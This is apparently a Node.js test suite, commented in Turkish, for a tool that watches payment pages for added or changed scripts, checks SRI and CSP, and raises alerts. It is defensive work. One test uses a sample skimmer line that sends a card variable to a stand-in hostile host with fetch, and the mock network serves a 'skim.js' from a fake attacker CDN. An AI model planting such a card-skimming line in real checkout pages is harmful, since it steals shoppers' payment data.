'use strict';

/**
 * Ödeme sayfası betik izleme sınaması. Ağ gerektirmez.
 *
 *   node tools/payscript-test.js
 *
 * Sınananlar:
 *   1. HTML'den betik çıkarma (dış, satır içi, yorum, veri bloğu, tekrar,
 *      sorgu dizesi, karakter varlıkları).
 *   2. SRI doğrulaması, CSP özeti, başlık karşılaştırması.
 *   3. Envanter karşılaştırması: eklenen, değişen, kaldırılan; indirilemeyen
 *      betik "değişti" SAYILMAZ (ölçülmeyen şey için alarm yok).
 *   4. inventoryPage: sahte guardedFetch ile uçtan uca, süre bütçesi.
 *   5. checkPage: taban çizgisinde uyarı YOK; sonra eklenen/değişen betik
 *      uyarı üretir ve onayı düşer; onay gerekçesiz olmaz.
 *   6. Yetki: başkasının alan adı reddedilir; plan sınırı uygulanır.
 *   7. Zamanlanmış koşu: planı olmayan hesabın sayfası atlanır.
 *   8. Ücretsiz araç (tool-check 'payscript').
 */

const assert = require('assert');
const crypto = require('crypto');
const ps = require('../api/_lib/payscript.js');
const psm = require('../api/_lib/payscript-monitor.js');
const toolcheck = require('../api/_lib/toolcheck.js');

let gecti = 0;
let kalan = 0;
const bekleyen = [];
function dene(ad, fn) {
  bekleyen.push(Promise.resolve().then(fn).then(function () {
    gecti++;
    console.log('  ok    ' + ad);
  }, function (e) {
    kalan++;
    console.log('  HATA  ' + ad + ' — ' + (e && e.message));
  }));
}

/* ------------------------------------------------------------------ */
/* Sahte ağ: guardedFetch ile aynı dönüş biçimi                          */
/* ------------------------------------------------------------------ */

function govde(text) {
  const buf = Buffer.from(text, 'utf8');
  let verildi = false;
  return {
    getReader: function () {
      return {
        read: function () {
          if (verildi) return Promise.resolve({ done: true });
          verildi = true;
          return Promise.resolve({ done: false, value: new Uint8Array(buf) });
        },
        cancel: function () { return Promise.resolve(); }
      };
    },
    cancel: function () { return Promise.resolve(); }
  };
}

function sahteAg(sayfalar) {
  const cagrilar = [];
  const fn = async function (url) {
    const href = url instanceof URL ? url.href : String(url);
    cagrilar.push(href);
    const s = sayfalar[href];
    if (!s) throw new Error('unreachable');
    if (s.hata) throw new Error(s.hata);
    return {
      response: { status: s.status || 200, headers: new Headers(s.headers || {}), body: govde(s.body || '') },
      finalUrl: new URL(href), chain: [], addresses: ['93.184.216.34']
    };
  };
  fn.cagrilar = cagrilar;
  return fn;
}

/* ------------------------------------------------------------------ */
/* Sahte veritabanı: kullanılan PostgREST alt kümesi                      */
/* ------------------------------------------------------------------ */

function sahteDb(baslangic) {
  const tablolar = JSON.parse(JSON.stringify(baslangic || {}));
  let sira = 1000;
  function kosul(filtre) {
    const m = /^([a-z_]+)=(eq|neq|in|is|lt)\.(.*)$/.exec(filtre);
    if (!m) return null;
    const alan = m[1], op = m[2], deger = decodeURIComponent(m[3]);
    return function (r) {
      const v = r[alan];
      if (op === 'eq') return String(v) === deger;
      if (op === 'neq') return String(v) !== deger;
      if (op === 'in') return deger.replace(/^\(|\)$/g, '').split(',').map(decodeURIComponent).indexOf(String(v)) !== -1;
      if (op === 'is') return deger === 'null' ? v === null || v === undefined : deger === 'true' ? v === true : v === false;
      if (op === 'lt') return v !== null && v !== undefined && Date.parse(v) < Date.parse(deger);
      return false;
    };
  }
  async function request(yol, opts) {
    const o = opts || {};
    const soru = yol.indexOf('?');
    const tablo = soru === -1 ? yol : yol.slice(0, soru);
    const param = soru === -1 ? '' : yol.slice(soru + 1);
    const satirlar = tablolar[tablo] = tablolar[tablo] || [];
    const kosullar = [];
    param.split('&').filter(Boolean).forEach(function (p) {
      if (/^(select|order|limit|on_conflict)=/.test(p)) return;
      if (/^or=/.test(p)) {
        const parcalar = decodeURIComponent(p.slice(4, -1)).split(',').map(function (x) {
          const i = x.indexOf('.');
          return kosul(x.slice(0, i) + '=' + x.slice(i + 1));
        });
        kosullar.push(function (r) { return parcalar.some(function (k) { return k && k(r); }); });
        return;
      }
      const k = kosul(p);
      if (k) kosullar.push(k);
    });
    const uyan = function (r) { return kosullar.every(function (k) { return k(r); }); };
    const yontem = o.method || 'GET';
    if (yontem === 'GET') return satirlar.filter(uyan).map(function (r) { return Object.assign({}, r); });
    if (yontem === 'POST') {
      const yeni = Object.assign({ id: tablo === 'cl_payment_pages' ? crypto.randomUUID() : ++sira }, o.body);
      Object.keys(yeni).forEach(function (k) { if (yeni[k] === undefined) delete yeni[k]; });
      satirlar.push(yeni);
      return [Object.assign({}, yeni)];
    }
    if (yontem === 'PATCH') {
      satirlar.filter(uyan).forEach(function (r) {
        Object.keys(o.body).forEach(function (k) { if (o.body[k] !== undefined) r[k] = o.body[k]; });
      });
      return null;
    }
    if (yontem === 'DELETE') {
      tablolar[tablo] = satirlar.filter(function (r) { return !uyan(r); });
      return null;
    }
    throw new Error('desteklenmeyen yöntem');
  }
  return { request: request, tablolar: tablolar };
}

const KULLANICI = '11111111-1111-4111-8111-111111111111';
const SAYFA_URL = 'https://magaza.com.tr/odeme';
const GTM = 'https://www.googletagmanager.com/gtm.js';
const KUTUPHANE = 'https://cdn.jsdelivr.net/npm/lib@1/lib.min.js';

function sayfaHtml(ekler) {
  return '<html><head>'
    + '<script src="' + GTM + '?id=GTM-1"></script>'
    + '<script src="/js/sepet.js?v=12"></script>'
    + '<script type="application/ld+json">{"a":1}</script>'
    + '<!-- <script src="https://kotu.example/yorumda.js"></script> -->'
    + '<script>window.csrf="a8f9d0c2b4e6f8a0b2c4d6e8";var n=1700000000;</script>'
    + (ekler || '')
    + '</head><body></body></html>';
}

function agKur(icerik) {
  const c = icerik || {};
  const sayfalar = {};
  sayfalar[SAYFA_URL] = { headers: { 'content-type': 'text/html; charset=utf-8', 'content-security-policy': "script-src 'self' 'unsafe-inline' https:" }, body: c.html || sayfaHtml() };
  sayfalar[GTM + '?id=GTM-1'] = { body: c.gtm || 'gtm-v1' };
  sayfalar['https://magaza.com.tr/js/sepet.js?v=12'] = { body: 'sepet-v1' };
  sayfalar[KUTUPHANE] = { body: 'lib-v1' };
  sayfalar['https://kotu-cdn.example/skim.js'] = { body: 'skimmer' };
  return sahteAg(sayfalar);
}

/* ================================================================== */
console.log('Ödeme sayfası betik izleme');

dene('betik çıkarma: dış, satır içi, veri bloğu, yorum, sorgu dizesi', function () {
  const r = ps.extractScripts(sayfaHtml(), SAYFA_URL);
  const dis = r.scripts.filter(function (s) { return s.kind === 'external'; });
  const ici = r.scripts.filter(function (s) { return s.kind === 'inline'; });
  assert.strictEqual(dis.length, 2, 'iki dış betik');
  assert.strictEqual(ici.length, 1, 'bir satır içi betik');
  assert.strictEqual(r.dataBlocks, 1, 'ld+json veri bloğu sayılır, envantere girmez');
  assert.ok(!r.scripts.some(function (s) { return /yorumda/.test(s.src || ''); }), 'yorumdaki etiket alınmaz');
  const gtm = dis.filter(function (s) { return s.host === 'www.googletagmanager.com'; })[0];
  assert.strictEqual(gtm.key, 'https://www.googletagmanager.com/gtm.js', 'anahtar sorgu dizesiz');
  assert.strictEqual(gtm.party, 'third');
  assert.strictEqual(gtm.provider, 'Google Tag Manager');
  const sepet = dis.filter(function (s) { return /sepet/.test(s.src); })[0];
  assert.strictEqual(sepet.party, 'first', 'magaza.com.tr göreli betik kendi alanı');
});

dene('aynı betik iki kez yazılmışsa bir kez sayılır; &amp; çözülür', function () {
  const html = '<script src="https://a.example/x.js?a=1&amp;b=2"></script><script src="https://a.example/x.js?a=1&b=2"></script>';
  const r = ps.extractScripts(html, 'https://magaza.com/odeme');
  assert.strictEqual(r.scripts.length, 1);
  assert.strictEqual(r.scripts[0].src, 'https://a.example/x.js?a=1&b=2');
});

dene('import map adresleri envantere girer, klasör eşlemesi atlanır', function () {
  const html = '<script type="importmap">{"imports":{"three":"https://cdn.jsdelivr.net/npm/three@0.160.0/build/three.module.js",'
    + '"three/addons/":"https://cdn.jsdelivr.net/npm/three@0.160.0/examples/jsm/"}}</script>'
    + '<script type="module" src="/space/space.js"></script>';
  const r = ps.extractScripts(html, 'https://atlasasistan.com/');
  const im = r.scripts.filter(function (s) { return s.via === 'importmap'; });
  assert.strictEqual(im.length, 1, 'yalnız dosya eşlemesi');
  assert.strictEqual(im[0].publicCdn, true);
  assert.strictEqual(im[0].party, 'third');
  assert.strictEqual(r.scripts.length, 2, 'modül betiği de envanterde');
  assert.strictEqual(r.dataBlocks, 1);
});

dene('satır içi betikte değişen belirteç ve sayı aynı betik sayılır', function () {
  const a = ps.extractScripts('<script>window.t="a8f9d0c2b4e6f8a0b2c4";var n=17;</script>', SAYFA_URL).scripts[0];
  const b = ps.extractScripts('<script>window.t="ffff00001111222233334";var n=99;</script>', SAYFA_URL).scripts[0];
  const c = ps.extractScripts('<script>fetch("https://kotu.example/k?c="+kart)</script>', SAYFA_URL).scripts[0];
  assert.strictEqual(a.key, b.key, 'belirteç/sayı farkı yeni betik değil');
  assert.notStrictEqual(a.key, c.key, 'farklı kod farklı betik');
  assert.ok(a.preview.length <= 120);
});

dene('SRI doğrulaması', function () {
  const buf = Buffer.from('console.log(1)');
  const iyi = 'sha384-' + crypto.createHash('sha384').update(buf).digest('base64');
  assert.strictEqual(ps.sriMatches(iyi, buf), true);
  assert.strictEqual(ps.sriMatches('sha384-AAAA', buf), false);
  assert.strictEqual(ps.sriMatches(null, buf), null);
  assert.strictEqual(ps.sriMatches('md5-xyz', buf), null, 'tanınmayan algoritma ölçülemedi sayılır');
});

dene('CSP özeti', function () {
  const zayif = ps.cspSummary("default-src 'self'; script-src 'self' 'unsafe-inline' https:", null);
  assert.strictEqual(zayif.enforced.unsafeInline, true);
  assert.strictEqual(zayif.enforced.wildcard, true);
  const nonce = ps.cspSummary("script-src 'nonce-abc' 'unsafe-inline' 'strict-dynamic'; report-to csp", null);
  assert.strictEqual(nonce.enforced.unsafeInline, false, 'nonce varken unsafe-inline yok sayılır');
  assert.strictEqual(nonce.enforced.reporting, true);
  assert.strictEqual(ps.cspSummary(null, "script-src 'self'").enforced, null);
});

dene('başlık karşılaştırması: ilk koşuda değişiklik yok', function () {
  const a = { 'content-security-policy': 'x', 'strict-transport-security': 'max-age=1' };
  assert.deepStrictEqual(ps.headersChanged(null, a), []);
  assert.deepStrictEqual(ps.headersChanged(a, Object.assign({}, a, { 'content-security-policy': 'y' })), ['content-security-policy']);
});

dene('envanter karşılaştırması', function () {
  const bilinen = [
    { id: 1, key: 'https://a.example/a.js', kind: 'external', hash: 'h1', status: 'approved' },
    { id: 2, key: 'https://b.example/b.js', kind: 'external', hash: 'h2', status: 'approved' },
    { id: 3, key: 'https://c.example/c.js', kind: 'external', hash: 'h3', status: 'approved' },
    { id: 4, key: 'https://d.example/d.js', kind: 'external', hash: 'h4', status: 'removed' }
  ];
  const simdi = [
    { key: 'https://a.example/a.js', kind: 'external', hash: 'h1' },
    { key: 'https://b.example/b.js', kind: 'external', hash: 'YENI' },
    { key: 'https://e.example/e.js', kind: 'external', hash: 'h5' },
    { key: 'https://d.example/d.js', kind: 'external', hash: 'h4' }
  ];
  const d = ps.diffInventory(bilinen, simdi);
  assert.deepStrictEqual(d.changed.map(function (s) { return s.key; }), ['https://b.example/b.js']);
  assert.deepStrictEqual(d.added.map(function (s) { return s.key; }).sort(), ['https://d.example/d.js', 'https://e.example/e.js'], 'kaldırılmış betik geri gelirse yeni sayılır');
  assert.deepStrictEqual(d.removed.map(function (s) { return s.key; }), ['https://c.example/c.js']);
  const indirilemedi = ps.diffInventory(bilinen.slice(0, 1), [{ key: 'https://a.example/a.js', kind: 'external', hash: null }]);
  assert.strictEqual(indirilemedi.changed.length, 0, 'ölçülmeyen betik değişti sayılmaz');
});

dene('inventoryPage: uçtan uca, bulgular ve sayılar', async function () {
  const html = sayfaHtml('<script src="' + KUTUPHANE + '"></script><script src="http://eski.example/x.js"></script>');
  const ag = agKur({ html: html });
  const inv = await ps.inventoryPage(SAYFA_URL, { fetch: ag });
  assert.ok(inv.ok, inv.code);
  assert.strictEqual(inv.counts.external, 4);
  assert.strictEqual(inv.counts.inline, 1);
  const kut = inv.scripts.filter(function (s) { return s.key === KUTUPHANE; })[0];
  assert.strictEqual(kut.hash, crypto.createHash('sha256').update('lib-v1').digest('hex'));
  assert.ok(/^sha384-/.test(kut.sriSuggestion), 'SRI önerisi');
  const ids = inv.findings.map(function (f) { return f.id; });
  ['insecure_script', 'public_cdn_no_sri', 'csp_weak'].forEach(function (id) { assert.ok(ids.indexOf(id) !== -1, id + ' bulgusu yok: ' + ids.join(',')); });
  assert.ok(inv.scripts.some(function (s) { return s.fetchError; }), 'indirilemeyen http:// betik işaretlenir');
});

dene('inventoryPage: HTML olmayan yanıt ve hata kodları', async function () {
  const ag = sahteAg({ 'https://magaza.com/api': { headers: { 'content-type': 'application/json' }, body: '{}' },
    'https://magaza.com/yok': { status: 404, body: '' } });
  assert.strictEqual((await ps.inventoryPage('https://magaza.com/api', { fetch: ag })).code, 'not_html');
  assert.strictEqual((await ps.inventoryPage('https://magaza.com/yok', { fetch: ag })).code, 'http_404');
  assert.strictEqual((await ps.inventoryPage('http://127.0.0.1/x', { fetch: ag })).code, 'blocked_target');
});

dene('inventoryPage: süre bütçesi dolunca kalan betikler indirilmez', async function () {
  let saat = 0;
  const ag = agKur({ html: sayfaHtml('<script src="' + KUTUPHANE + '"></script>') });
  const yavas = async function (u, o) { saat += 20000; return ag(u, o); };
  const inv = await ps.inventoryPage(SAYFA_URL, { fetch: yavas, now: function () { return saat; }, budgetMs: 10000 });
  assert.ok(inv.ok);
  assert.ok(inv.skipped > 0, 'atlanan betik sayısı raporlanır');
});

/* ------------------------------ izleme ------------------------------ */

function hazirlik(icerik) {
  const db = sahteDb({ cl_subscriptions: [{ user_id: KULLANICI, plan: 'pro', domain: 'magaza.com.tr', active: true }] });
  const uyarilar = [];
  let ag = agKur(icerik);
  const deps = {
    db: db,
    isVerified: async function () { return false; },
    inventory: function (url) { return ps.inventoryPage(url, { fetch: ag }); },
    raise: async function (target, kind, sev, data, key) { uyarilar.push({ target: target, kind: kind, sev: sev, data: data, key: key }); return true; }
  };
  return { db: db, deps: deps, uyarilar: uyarilar, agDegistir: function (i) { ag = agKur(i); } };
}

dene('checkPage: taban çizgisinde uyarı yok, sonra eklenen ve değişen betik uyarı üretir', async function () {
  const h = hazirlik();
  const ek = await psm.addPage({ id: KULLANICI }, 'pro', SAYFA_URL, 'Ödeme', h.deps);
  assert.ok(ek.ok, ek.code);
  assert.strictEqual(ek.check.baseline, true);
  assert.strictEqual(h.uyarilar.length, 0, 'taban çizgisinde uyarı yok');
  const betikler = h.db.tablolar.cl_payment_scripts;
  assert.strictEqual(betikler.length, 3);
  assert.ok(betikler.every(function (s) { return s.status === 'pending'; }), 'ilk kayıtta hepsi onay bekler');

  /* Hepsini onayla. */
  const onay = await psm.approve(KULLANICI, ek.pageId, betikler.map(function (s) { return s.id; }), 'mağaza altyapısı', h.db);
  assert.ok(onay.ok, onay.code);
  assert.ok(h.db.tablolar.cl_payment_scripts.every(function (s) { return s.status === 'approved'; }));

  /* Saldırgan GTM'i değiştirir ve bir betik ekler. */
  h.agDegistir({ gtm: 'gtm-v2-kotu', html: sayfaHtml('<script src="https://kotu-cdn.example/skim.js"></script>') });
  const sayfa = h.db.tablolar.cl_payment_pages[0];
  const r = await psm.checkPage(sayfa, h.deps);
  assert.ok(r.ok);
  assert.deepStrictEqual(r.diff, { added: 1, changed: 1, removed: 0, headers: 0 });
  assert.strictEqual(h.uyarilar.length, 1);
  assert.strictEqual(h.uyarilar[0].kind, 'script_change');
  assert.strictEqual(h.uyarilar[0].sev, 'critical');
  assert.strictEqual(h.uyarilar[0].data.added, 1);
  const gtm = h.db.tablolar.cl_payment_scripts.filter(function (s) { return s.host === 'www.googletagmanager.com'; })[0];
  assert.strictEqual(gtm.status, 'pending', 'içeriği değişen betiğin onayı düşer');
  assert.strictEqual(gtm.justification, null);
  const yeni = h.db.tablolar.cl_payment_scripts.filter(function (s) { return s.host === 'kotu-cdn.example'; })[0];
  assert.strictEqual(yeni.status, 'pending');
  assert.ok(!('content' in yeni), 'betik içeriği saklanmaz');

  /* Aynı durum tekrar kontrol edilirse yeni uyarı yok. */
  const tekrar = await psm.checkPage(h.db.tablolar.cl_payment_pages[0], h.deps);
  assert.deepStrictEqual(tekrar.diff, { added: 0, changed: 0, removed: 0, headers: 0 });
  assert.strictEqual(h.uyarilar.length, 1);
});

dene('checkPage: güvenlik başlığı değişikliği uyarı (warning) üretir; ham değer saklanmaz', async function () {
  const h = hazirlik();
  const ek = await psm.addPage({ id: KULLANICI }, 'pro', SAYFA_URL, '', h.deps);
  const sayfa = h.db.tablolar.cl_payment_pages[0];
  assert.ok(!JSON.stringify(sayfa.headers_hash).includes('unsafe-inline'), 'CSP ham değeri saklanmaz');
  /* CSP kaldırıldı */
  const ag = agKur();
  h.deps.inventory = function (url) {
    return ps.inventoryPage(url, { fetch: async function (u, o) {
      const r = await ag(u, o);
      if ((u.href || String(u)) === SAYFA_URL) r.response.headers.delete('content-security-policy');
      return r;
    } });
  };
  const r = await psm.checkPage(sayfa, h.deps);
  assert.deepStrictEqual(r.diff.headers, 1, ek.pageId);
  assert.strictEqual(h.uyarilar[0].sev, 'warning');
  assert.deepStrictEqual(h.uyarilar[0].data.headers, ['content-security-policy']);
});

dene('checkPage: sayfa açılamazsa hata kaydedilir, uyarı ve envanter değişmez', async function () {
  const h = hazirlik();
  await psm.addPage({ id: KULLANICI }, 'pro', SAYFA_URL, '', h.deps);
  h.deps.inventory = async function () { return { ok: false, code: 'timeout' }; };
  const sayfa = h.db.tablolar.cl_payment_pages[0];
  const r = await psm.checkPage(sayfa, h.deps);
  assert.strictEqual(r.ok, false);
  assert.strictEqual(h.db.tablolar.cl_payment_pages[0].last_status, 'timeout');
  assert.strictEqual(h.db.tablolar.cl_payment_pages[0].fail_count, 1);
  assert.strictEqual(h.uyarilar.length, 0);
  assert.ok(h.db.tablolar.cl_payment_scripts.every(function (s) { return s.status === 'pending'; }));
});

dene('onay: gerekçesiz, boş seçim ve başkasının sayfası reddedilir', async function () {
  const h = hazirlik();
  const ek = await psm.addPage({ id: KULLANICI }, 'pro', SAYFA_URL, '', h.deps);
  const ids = h.db.tablolar.cl_payment_scripts.map(function (s) { return s.id; });
  assert.strictEqual((await psm.approve(KULLANICI, ek.pageId, ids, '  ', h.db)).code, 'justification_required');
  assert.strictEqual((await psm.approve(KULLANICI, ek.pageId, ids, 'x'.repeat(301), h.db)).code, 'justification_too_long');
  assert.strictEqual((await psm.approve(KULLANICI, ek.pageId, [], 'gerekçe', h.db)).code, 'nothing_selected');
  assert.strictEqual((await psm.approve('22222222-2222-4222-8222-222222222222', ek.pageId, ids, 'gerekçe', h.db)).code, 'not_found');
});

dene('yetki ve plan: başka alan adı, http, plan sınırı, tekrar', async function () {
  const h = hazirlik();
  assert.strictEqual((await psm.addPage({ id: KULLANICI }, 'free', SAYFA_URL, '', h.deps)).code, 'plan_required');
  assert.strictEqual((await psm.addPage({ id: KULLANICI }, 'pro', 'https://rakip.com/odeme', '', h.deps)).code, 'ownership_required');
  assert.strictEqual((await psm.addPage({ id: KULLANICI }, 'pro', 'http://magaza.com.tr/odeme', '', h.deps)).code, 'https_required');
  assert.ok((await psm.addPage({ id: KULLANICI }, 'pro', SAYFA_URL, '', h.deps)).ok);
  assert.strictEqual((await psm.addPage({ id: KULLANICI }, 'pro', SAYFA_URL, '', h.deps)).code, 'already_added');
  assert.strictEqual((await psm.addPage({ id: KULLANICI }, 'pro', 'https://www.magaza.com.tr/sepet', '', h.deps)).code, 'limit_reached');
  /* Doğrulanmış alan adı aboneliktekinden farklı olabilir. */
  h.deps.isVerified = async function (uid, host) { return host === 'ikinci.com'; };
  const ent = await psm.addPage({ id: KULLANICI }, 'enterprise', 'https://ikinci.com/odeme', '', Object.assign({}, h.deps, { inventory: async function () { return { ok: false, code: 'timeout' }; } }));
  assert.ok(ent.ok, ent.code);
});

dene('zamanlanmış koşu: planı düşen hesabın sayfası atlanır, aralık uygulanır', async function () {
  const db = sahteDb({
    cl_subscriptions: [{ user_id: KULLANICI, plan: 'pro', active: true }],
    cl_payment_pages: [
      { id: 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa', user_id: KULLANICI, domain: 'magaza.com.tr', url: SAYFA_URL, last_checked_at: null, baseline_at: null, headers_hash: {} },
      { id: 'bbbbbbbb-bbbb-4bbb-8bbb-bbbbbbbbbbbb', user_id: '33333333-3333-4333-8333-333333333333', domain: 'b.com', url: 'https://b.com/o', last_checked_at: null, baseline_at: null, headers_hash: {} },
      { id: 'cccccccc-cccc-4ccc-8ccc-cccccccccccc', user_id: KULLANICI, domain: 'magaza.com.tr', url: SAYFA_URL + '2', last_checked_at: new Date(Date.now() - 8 * 3600 * 1000).toISOString(), baseline_at: null, headers_hash: {} }
    ]
  });
  const kosulan = [];
  const r = await psm.runDue(5, { db: db, inventory: async function (u) { kosulan.push(u); return { ok: false, code: 'timeout' }; } });
  assert.deepStrictEqual(kosulan, [SAYFA_URL], 'yalnızca planı olan ve zamanı gelen sayfa');
  assert.strictEqual(r.length, 1);
});

dene('ücretsiz araç: tool-check payscript', async function () {
  const ag = agKur({ html: sayfaHtml('<script src="' + KUTUPHANE + '"></script>') });
  const r = await toolcheck.run('payscript', SAYFA_URL, { fetch: ag });
  assert.ok(r.ok, r.code);
  assert.strictEqual(r.type, 'payscript');
  assert.strictEqual(r.counts.external, 3);
  assert.ok(r.scripts.every(function (s) { return !('hash' in s); }), 'araç sonucunda özet yok, yalnız gereken alanlar');
  assert.ok(r.findings.some(function (f) { return f.id === 'public_cdn_no_sri'; }));
  assert.ok(toolcheck.TYPES.indexOf('payscript') !== -1);
});

dene('uyarı metinleri: telegram, e-posta ve panel script_change biliyor', function () {
  const tg = require('../api/_lib/telegram.js');
  const metin = tg.mesaj.izlemeUyarisi('script_change', 'magaza.com.tr', { added: 1, changed: 2, removed: 0, headers: ['content-security-policy'] });
  assert.ok(/Ödeme sayfasında değişiklik/.test(metin) && /yeni 1/.test(metin), metin);
  const fs = require('fs');
  const path = require('path');
  const panel = fs.readFileSync(path.join(__dirname, '..', 'dashboard.js'), 'utf8');
  assert.ok(/al_script_change:/.test(panel), 'panel metni yok');
  const mailer = fs.readFileSync(path.join(__dirname, '..', 'api', '_lib', 'mailer.js'), 'utf8');
  assert.ok(/script_change:/.test(mailer), 'e-posta metni yok');
  const goc = fs.readFileSync(path.join(__dirname, '..', 'db', 'migrations', '014_payment_script_monitor.sql'), 'utf8');
  assert.ok(/'script_change'/.test(goc), 'göç uyarı türünü eklemiyor');
});

Promise.all(bekleyen).then(function () {
  console.log('\nÖdeme sayfası sınaması: ' + gecti + ' / ' + (gecti + kalan) + ' geçti');
  if (kalan) process.exit(1);
});
